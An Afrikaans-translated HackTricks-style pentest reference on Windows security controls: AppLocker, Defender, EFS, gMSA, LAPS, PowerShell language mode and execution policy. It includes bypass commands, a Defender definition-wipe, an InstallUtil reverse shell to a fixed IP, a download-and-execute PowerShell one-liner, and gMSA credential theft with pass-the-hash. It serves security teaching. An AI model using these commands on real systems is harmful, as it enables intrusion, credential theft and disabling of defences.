# <span class="translation-source-anchor" id="windows-security-controls"></span>Windows-sekuriteitsbeheermaatreëls

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>AppLocker-beleid

’n Toepassingswitlys is ’n lys van goedgekeurde sagtewaretoepassings of uitvoerbare lêers wat op ’n stelsel teenwoordig mag wees en daarop uitgevoer mag word. Die doel is om die omgewing te beskerm teen skadelike wanware en sagteware wat nie goedgekeur is nie en nie aan ’n organisasie se spesifieke sakebehoeftes voldoen nie.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) is Microsoft se **oplossing vir toepassingswitlyste** en gee stelsel administrateurs beheer oor **watter toepassings en lêers gebruikers kan uitvoer**. Dit bied **fyn beheer** oor uitvoerbare lêers, skrifte, Windows-installeerderlêers, DLL’s, verpakte toepassings en installeerders vir verpakte toepassings.\
Dit is algemeen dat organisasies **cmd.exe en PowerShell.exe blokkeer** en skryftoegang tot sekere gidse beperk, **maar dit kan alles omseil word**.

### <span class="translation-source-anchor" id="check"></span>Kontroleer

Kyk watter lêers/-uitbreidings op die swartlys/witlys is:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

Hierdie registerpad bevat die konfigurasies en beleide wat deur AppLocker toegepas word, en bied ’n manier om die huidige stel reëls wat op die stelsel afgedwing word, na te gaan:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Omseiling

- Nuttige **skryfbare vouers** om AppLocker-beleid te omseil: As AppLocker toelaat dat enigiets binne `C:\Windows\System32` of `C:\Windows` uitgevoer word, is daar **skryfbare vouers** wat jy kan gebruik om dit **te omseil**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Algemeen **vertroude** [**"LOLBAS'e"**](https://lolbas-project.github.io/)-binêre lêers kan ook nuttig wees om AppLocker te omseil.
- **Swak opgestelde reëls kan ook omseil word**
  - Byvoorbeeld, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, jy kan enige plek ’n **lêergids met die naam `allowed`** skep, en dit sal toegelaat word.
  - Organisasies fokus ook dikwels daarop om die **uitvoerbare lêer `%System32%\WindowsPowerShell\v1.0\powershell.exe` te blokkeer**, maar vergeet van die **ander** [**liggings van PowerShell-uitvoerbare lêers**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), soos `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` of `PowerShell_ISE.exe`.
- **DLL-afdwinging word baie selde geaktiveer** weens die bykomende las wat dit op ’n stelsel kan plaas en die hoeveelheid toetsing wat nodig is om te verseker dat niks breek nie. Deur dus **DLL’s as agterdeure te gebruik, kan AppLocker omseil word**.
- Jy kan [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) of [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) gebruik om **PowerShell** -kode in enige proses uit te voer en AppLocker te omseil. Vir meer inligting, kyk na: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Berging van aanmeldbewyse

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Sekuriteitsrekeningbestuurder (SAM)

Plaaslike aanmeldbewyse is in hierdie lêer; die wagwoorde is gehash.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Plaaslike sekuriteitsowerheid (LSA) - LSASS

Die **bewyse** (gehash) word om enkel-aanmelding moontlik te maak in die **geheue** van hierdie substelsel **gestoor** .\
**LSA** administreer die plaaslike **sekuriteitsbeleid** (wagwoordbeleid, gebruikertoestemmings...), **verifikasie**, **toegangstekens**...\
LSA sal die een wees wat die verskafte geloofsbriewe in die **SAM** -lêer sal **nagaan** (vir ’n plaaslike aanmelding) en met die **domeinbeheerder** sal **kommunikeer** om ’n domeingebruiker te verifieer.

Die **geloofsbriewe** word in die **LSASS-proses** **gestoor** : Kerberos-kaartjies, NT- en LM-hashes, maklik ontsyferbare wagwoorde.

### <span class="translation-source-anchor" id="lsa-secrets"></span>LSA-geheime

LSA kan sommige geloofsbriewe op skyf stoor:

- Wagwoord van die rekenaarrekening in Active Directory (domeinbeheerder nie bereikbaar nie).
- Wagwoorde van Windows-diensrekeninge
- Wagwoorde vir geskeduleerde take
- Meer (wagwoord van IIS-toepassings...)

### NTDS.dit

Dit is die databasis van Active Directory. Dit kom slegs op domeinbeheerders voor.

## <span class="translation-source-anchor" id="defender"></span>Verdediger

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) is ’n antivirusprogram wat in Windows 10 en Windows 11, asook in weergawes van Windows Server, beskikbaar is. Dit **blokkeer** algemene pentestoerusting soos **`WinPEAS`**. Daar is egter maniere om hierdie **beskerming te omseil**.

### <span class="translation-source-anchor" id="check-1"></span>Kontroleer

Om die **Defender** -**status** na te gaan, kan jy die PS-cmdlet **`Get-MpComputerStatus`** uitvoer (kyk na die waarde van **`RealTimeProtectionEnabled`** om te sien of dit aktief is):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Om dit te enumereer, kan jy ook die volgende uitvoer:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Geënkripteerde lêerstelsel (EFS)

EFS beveilig lêers deur enkripsie te gebruik, met behulp van ’n **simmetriese sleutel** bekend as die **lêerenkripsiesleutel (FEK)**. Hierdie sleutel word met die gebruiker se **publieke sleutel** geënkripteer en in die lêer se $EFS-**alternatiewe datastroom** gestoor. Wanneer dekripsie nodig is, word die ooreenstemmende **private sleutel** van die gebruiker se digitale sertifikaat gebruik om die FEK uit die $EFS-stroom te dekripteer. Meer besonderhede kan [hier](https://en.wikipedia.org/wiki/Encrypting_File_System) gevind word.

**Dekripsiescenario’s sonder dat die gebruiker dit begin** sluit in:

- Wanneer lêers of vouers na ’n nie-EFS-lêerstelsel, soos [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), verskuif word, word hulle outomaties gedekripteer.
- Geënkripteerde lêers wat oor die netwerk via die SMB/CIFS-protokol gestuur word, word voor versending gedekripteer.

Hierdie enkripsiemetode bied die eienaar **deursigtige toegang** tot geënkripteerde lêers. Om bloot die eienaar se wagwoord te verander en aan te meld, sal egter nie dekripsie moontlik maak nie.

**Belangrike punte**:

- EFS gebruik ’n simmetriese FEK wat met die gebruiker se publieke sleutel geënkripteer is.
- Dekripsie gebruik die gebruiker se private sleutel om toegang tot die FEK te verkry.
- Outomatiese dekripsie vind onder spesifieke omstandighede plaas, soos wanneer na FAT32 gekopieer word of tydens netwerkversending.
- Die eienaar kan sonder bykomende stappe toegang tot geënkripteerde lêers verkry.

### <span class="translation-source-anchor" id="check-efs-info"></span>Gaan EFS-inligting na

Kyk of ’n **gebruiker** hierdie **diens** **gebruik het** deur te kyk of hierdie pad bestaan:`C:\users\<username>\appdata\roaming\Microsoft\Protect`

Kyk **wie** **toegang** tot die lêer het met cipher /c \<file>\
Jy kan ook `cipher /e` en `cipher /d` binne ’n vouer gebruik om al die lêers te **enkripteer** en te **dekripteer**

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Dekripteer EFS-lêers

#### <span class="translation-source-anchor" id="being-authority-system"></span>As die gesaghebbende stelsel wees

Hierdie metode vereis dat die **slagoffergebruiker** ’n **proses** binne die gasheer **laat loop** . As dit die geval is, kan jy met ’n `meterpreter`-sessie die gebruiker se proses-token naboots (`impersonate_token` van `incognito`). Of jy kan eenvoudig na die gebruiker se proses `migrate`.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>As jy die gebruiker se wagwoord ken

Mimikatz dokumenteer hoe om die gebruiker se sertifikaat-/private-sleutel-materiaal in te voer en EFS-beskermde lêers te dekripteer wanneer die wagwoord bekend is.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Groepbestuurde diensrekeninge (gMSA)

Microsoft het **groepbestuurde diensrekeninge (gMSA)** ontwikkel om die bestuur van diensrekeninge in IT-infrastrukture te vereenvoudig. Anders as tradisionele diensrekeninge waarvoor die instelling "**Wagwoord verval nooit**" dikwels geaktiveer is, bied gMSA’s ’n veiliger en makliker bestuurbare oplossing:

- **Outomatiese wagwoordbestuur**: gMSA’s gebruik ’n komplekse wagwoord van 240 karakters wat outomaties verander volgens die domein- of rekenaarbeleid. Hierdie proses word deur Microsoft se Key Distribution Service (KDC) hanteer, wat die behoefte aan handmatige wagwoordopdaterings uitskakel.
- **Verbeterde sekuriteit**: Hierdie rekeninge kan nie gesluit word nie en kan nie vir interaktiewe aanmeldings gebruik word nie, wat hul sekuriteit verbeter.
- **Ondersteuning vir verskeie gashere**: gMSA’s kan oor verskeie gashere gedeel word, wat hulle ideaal maak vir dienste wat op verskeie bedieners loop.
- **Vermoë om geskeduleerde take uit te voer**: Anders as bestuurde diensrekeninge, ondersteun gMSA's die uitvoering van geskeduleerde take.
- **Vereenvoudigde SPN-bestuur**: Die stelsel werk die dienshoofnaam (SPN) outomaties by wanneer daar veranderinge aan die rekenaar se sAMaccount-besonderhede of DNS-naam is, wat SPN-bestuur vereenvoudig.

Die wagwoorde vir gMSA's word in die LDAP-eienskap _**msDS-ManagedPassword**_ gestoor en word elke 30 dae outomaties deur domeinbeheerders (DC's) teruggestel. Hierdie wagwoord, 'n geënkripteerde databasis bekend as [MSDS-MANAGEDPASSWORD_BLOB](https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e), kan slegs deur gemagtigde administrateurs en die bedieners waarop die gMSA's geïnstalleer is, verkry word, wat 'n veilige omgewing verseker. Om toegang tot hierdie inligting te verkry, word 'n beveiligde verbinding soos LDAPS vereis, of die verbinding moet met 'Sealing & Secure' geverifieer word.

![NTLM-verifikasie aflos om 'n gMSA-wagwoord te verkry](../../images/asd1.png)<sup>[[1]](#references)</sup>

Jy kan hierdie wagwoord met [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**:**<sup>[[2]](#references)</sup> lees

```
/GMSAPasswordReader --AccountName jkohler
```

[**Vind meer inligting in die geargiveerde oorspronklike navorsing**](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/).<sup>[[1]](#references)</sup>

Dieselfde navorsing verduidelik hoe 'n **NTLM-aflosaanval** 'n **gMSA-wagwoord** kan bekom wanneer die afgeloste sekuriteitsidentiteit gemagtig is om `msDS-ManagedPassword` te lees.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-acl-chaining-to-read-gmsa-managed-password-genericall---readgmsapassword"></span>Misbruik van ACL-kettingvorming om 'n gMSA-bestuurde wagwoord te lees (GenericAll -> ReadGMSAPassword)

In baie omgewings kan gebruikers met lae voorregte sonder 'n kompromittering van die DC toegang tot gMSA-geheime kry deur verkeerd gekonfigureerde objek-ACL's te misbruik:<sup>[[3]](#references)</sup>

- 'n Groep wat jy kan beheer (bv. via GenericAll/GenericWrite) kry `ReadGMSAPassword`-toestemming oor 'n gMSA.
- Deur jouself by daardie groep te voeg, verkry jy die reg om die gMSA se `msDS-ManagedPassword`-blob via LDAP te lees en bruikbare NTLM-geloofsbriewe af te lei.

Tipiese werkvloei:

1) Vind die pad met BloodHound en merk jou vastrapplek-sekuriteitsidentiteite as Owned. Soek na kante soos:
   - GroupA het GenericAll op GroupB; GroupB kan die gMSA-wagwoord lees

2) Voeg jouself by die tussengroep wat jy beheer (voorbeeld met bloodyAD):

```bash
bloodyAD --host <DC.FQDN> -d <domain> -u <user> -p <pass> add groupMember <GroupWithReadGmsa> <user>
```

3) Lees die gMSA-bestuurde wagwoord via LDAP en lei die NTLM-hash af. NetExec outomatiseer die onttrekking van `msDS-ManagedPassword` en die omskakeling na NTLM:

```bash
# Shows PrincipalsAllowedToReadPassword and computes NTLM automatically
netexec ldap <DC.FQDN> -u <user> -p <pass> --gmsa
# Account: mgtsvc$  NTLM: edac7f05cded0b410232b7466ec47d6f
```

4) Verifieer as die gMSA met die NTLM-hash (geen gewone teks is nodig nie). As die rekening in Remote Management Users is, sal WinRM direk werk:

```bash
# SMB / WinRM as the gMSA using the NT hash
netexec smb   <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
netexec winrm <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
```

Notes:
- LDAP-lesings van `msDS-ManagedPassword` vereis seëling (bv. LDAPS/sign+seal). Gereedskap hanteer dit outomaties.
- gMSA's kry dikwels plaaslike regte soos WinRM; bevestig groep-lidmaatskap (bv. Remote Management Users) om laterale beweging te beplan.
- As jy net die blob nodig het om self die NTLM te bereken, sien die struktuur van MSDS-MANAGEDPASSWORD_BLOB.

'n Ander ACL-pad is 'n skryftoestemming op die gMSA-objek self. `msDS-GroupMSAMembership` is die sekuriteitsbeskrywer wat bepaal watter sekuriteitsidentiteite die bestuurde wagwoord mag verkry. Die skema-GUID is `888eedd6-ce04-df40-b462-b8a50e41ba38`. ’n Presiese `WriteProperty`-ACE op daardie kenmerk vir ’n groep wat jy beheer, kan ’n kandidaat wees om die leserslys te verander; dit is iets anders as om reeds as ’n leser gelys te wees. Bevestig die volledige DACL, weierings- en oorgeërfde ACE’s, en effektiewe toestemmings voordat jy die pad as bruikbaar beskou. ’n Nuwe groeplidmaatskap vereis ook ’n verfrisde token/sessie voordat jy probeer om ’n wagwoord te lees.<sup>[[7]](#references)</sup>



## LAPS

Die **Local Administrator Password Solution (LAPS)**, wat by [Microsoft](https://www.microsoft.com/en-us/download/details.aspx?id=46899) afgelaai kan word, maak die bestuur van plaaslike Administrator-wagwoorde moontlik. Hierdie wagwoorde, wat **ewekansig gegenereer**, uniek en **gereeld verander** word, word sentraal in Active Directory gestoor. Toegang tot hierdie wagwoorde word deur middel van ACL’s tot gemagtigde gebruikers beperk. Met voldoende toegekende toestemmings word die vermoë om plaaslike administrateurwagwoorde te lees, verskaf.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>PS-beperkte taalmodus

PowerShell [**Beperkte taalmodus**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) **sluit baie van die funksies af** wat nodig is om PowerShell doeltreffend te gebruik, soos die blokkering van COM-objekte, die toelating van slegs goedgekeurde .NET-tipes, XAML-gebaseerde werkvloeie, PowerShell-klasse en meer.

### <span class="translation-source-anchor" id="check-2"></span>**Kontroleer**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Omseiling

```bash
#Easy bypass
Powershell -version 2
```

Op huidige Windows-weergawes werk daardie omseiling nie meer nie, maar jy kan [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM) gebruik.\
**Om dit te kompileer, moet jy dalk** **’n** _**Verwysing byvoeg**_ -> _Deurblaai_ ->_Deurblaai_ -> voeg by `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` en **verander die projek na .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Direkte omseiling:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Omgekeerde dop:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Jy kan [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) of [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) gebruik om **PowerShell-kode uit te voer** in enige proses en die beperkte modus te omseil. Vir meer inligting, kyk hier: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>PS-uitvoeringsbeleid

By verstek is dit op **restricted.** gestel. Belangrikste maniere om hierdie beleid te omseil:

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Meer inligting is [hier](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[5]](#references)</sup> te vind

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Sekuriteitsondersteuningsverskaffer-koppelvlak (SSPI)

Dit is die API wat gebruik kan word om gebruikers te staaf.

SSPI kies ’n geskikte verifikasieprotokol vir twee masjiene wat kommunikeer, en verkies Kerberos wanneer dit beskikbaar is. Hierdie protokolle word geïmplementeer deur Security Support Providers (SSP’s), wat as DLL’s op Windows geïnstalleer word; albei eweknieë moet die onderhandelde verskaffer ondersteun.

### <span class="translation-source-anchor" id="main-ssps"></span>Belangrikste SSP’s

- **Kerberos**: Die voorkeurkeuse
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** en **NTLMv2**: Om redes van verenigbaarheid
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: Webbedieners en LDAP; wagwoord in die vorm van ’n MD5-hash
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL en TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: Dit word gebruik om te onderhandel oor die protokol wat gebruik moet word (Kerberos of NTLM; Kerberos is die verstekkeuse)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>Die onderhandeling kan verskeie metodes of net een aanbied.

<a id="uac"></a>

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC – Gebruikersrekeningbeheer

[Gebruikersrekeningbeheer (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) is ’n kenmerk wat **’n toestemmingsboodskap vir aksies met verhoogde regte** moontlik maak.


{{#ref}}
uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Relê vir gMSA – cube0x0 (Internet Archive)](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/)
- [2] [GMSAPasswordReader](https://github.com/rvazarkar/GMSAPasswordReader)
- [3] [HTB Sendai – 0xdf: gMSA via ’n ketting van regte na WinRM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [4] [darthsidious – Omseiling van AppLocker en PowerShell se beperkte taalmodus](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [5] [NetSPI – 15 maniere om die PowerShell-uitvoeringsbeleid te omseil](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [6] [hoe om ~ EFS-lêers te dekripteer](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [7] [Microsoft - ms-DS-GroupMSAMembership-kenmerk](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)

{{#include ../../banners/hacktricks-training.md}}
